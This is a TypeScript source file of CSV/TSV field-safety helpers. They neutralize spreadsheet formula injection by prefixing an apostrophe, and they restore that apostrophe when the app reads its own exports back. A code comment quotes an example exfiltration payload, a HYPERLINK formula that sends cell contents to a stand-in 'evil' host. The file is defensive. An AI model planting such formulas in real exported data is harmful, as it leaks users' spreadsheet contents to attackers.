// Shared CSV/TSV field-safety helpers for the RFC-4180 exporters
// (csv.ts, tsv.ts, metadata-csv.ts) and their inverse for the CSV/TSV
// readers (parseCsvRows in parsers/csv-bilingual.ts).
import { OUR_EXPORT_HEADERS } from "./csv-headers"
//
// neutralizeFormulaLeader guards against CSV/formula injection: a cell value
// that starts with =, +, -, @, tab, or CR is interpreted as a live formula
// by Excel/Sheets/LibreOffice on open (e.g. a translated string of
// `=HYPERLINK("http://evil/?"&A1,"x")` can exfiltrate the sheet, or trigger
// DDE/command execution in older Excel). Cell content in this app is
// attacker-reachable — imported source text and translator-typed target
// text both flow into these exporters unmodified — so every field is
// neutralized before RFC-4180 quoting, not just ones we "expect" to be
// risky. Prefixing with a bare apostrophe is the standard mitigation
// (OWASP CSV Injection cheat sheet): spreadsheet apps treat a leading `'`
// as "force text" and hide it from the rendered cell.
const FORMULA_LEADER_CHARS = new Set(["=", "+", "-", "@", "\t", "\r"])

export function neutralizeFormulaLeader(value: string): string {
  // AQU-1311: a value that is apostrophes followed by a guarded character
  // gets one more apostrophe too, so restoreFormulaLeader gives it back
  // exactly (`'- x` exports as `''- x` and reads back as `'- x`).
  let i = 0
  while (value[i] === "'") i++
  if (i < value.length && FORMULA_LEADER_CHARS.has(value[i])) {
    return `'${value}`
  }
  return value
}

// AQU-1311: the inverse of neutralizeFormulaLeader, for reading one of our
// CSV or TSV files back. Spreadsheets show the apostrophe as part of the cell
// text when they open a file, so an exported `'- Bonjour` would otherwise come
// back as `'- Bonjour`. Drops exactly one leading apostrophe, and only when the
// field is apostrophes followed by a guarded character: `'- Bonjour` →
// `- Bonjour`, `''- Bonjour` → `'- Bonjour`, `'Tis` stays `'Tis`. Readers call
// it only on a file that is ours (isOurExportHeader): in anyone else's file a
// leading apostrophe is the file's own text.
export function restoreFormulaLeader(value: string): string {
  if (value[0] !== "'") return value
  let i = 1
  while (value[i] === "'") i++
  return i < value.length && FORMULA_LEADER_CHARS.has(value[i]) ? value.slice(1) : value
}

/**
 * q124 (AQU-1311 / AQU-2593): is this the header row one of our CSV/TSV
 * exporters writes? Compared name by name, exactly, after what a spreadsheet's
 * resave adds: a byte-order mark, spaces around a name, empty cells at the end.
 */
export function isOurExportHeader(row: readonly string[] | undefined): boolean {
  if (!row) return false
  const names = row.map((cell, i) => (i === 0 ? cell.replace(/^\uFEFF/, "") : cell).trim())
  while (names.length > 0 && names[names.length - 1] === "") names.pop()
  return OUR_EXPORT_HEADERS.some((header) => header.length === names.length && header.every((name, i) => name === names[i]))
}

/**
 * q124: the rows of a CSV/TSV (or a sheet saved from one), with the export's
 * guard apostrophe dropped from every field when the first row is one of our
 * headers. Any other file is returned as it is, every apostrophe kept.
 */
export function restoreOurExportRows(rows: string[][]): string[][] {
  return isOurExportHeader(rows[0]) ? rows.map((row) => row.map(restoreFormulaLeader)) : rows
}
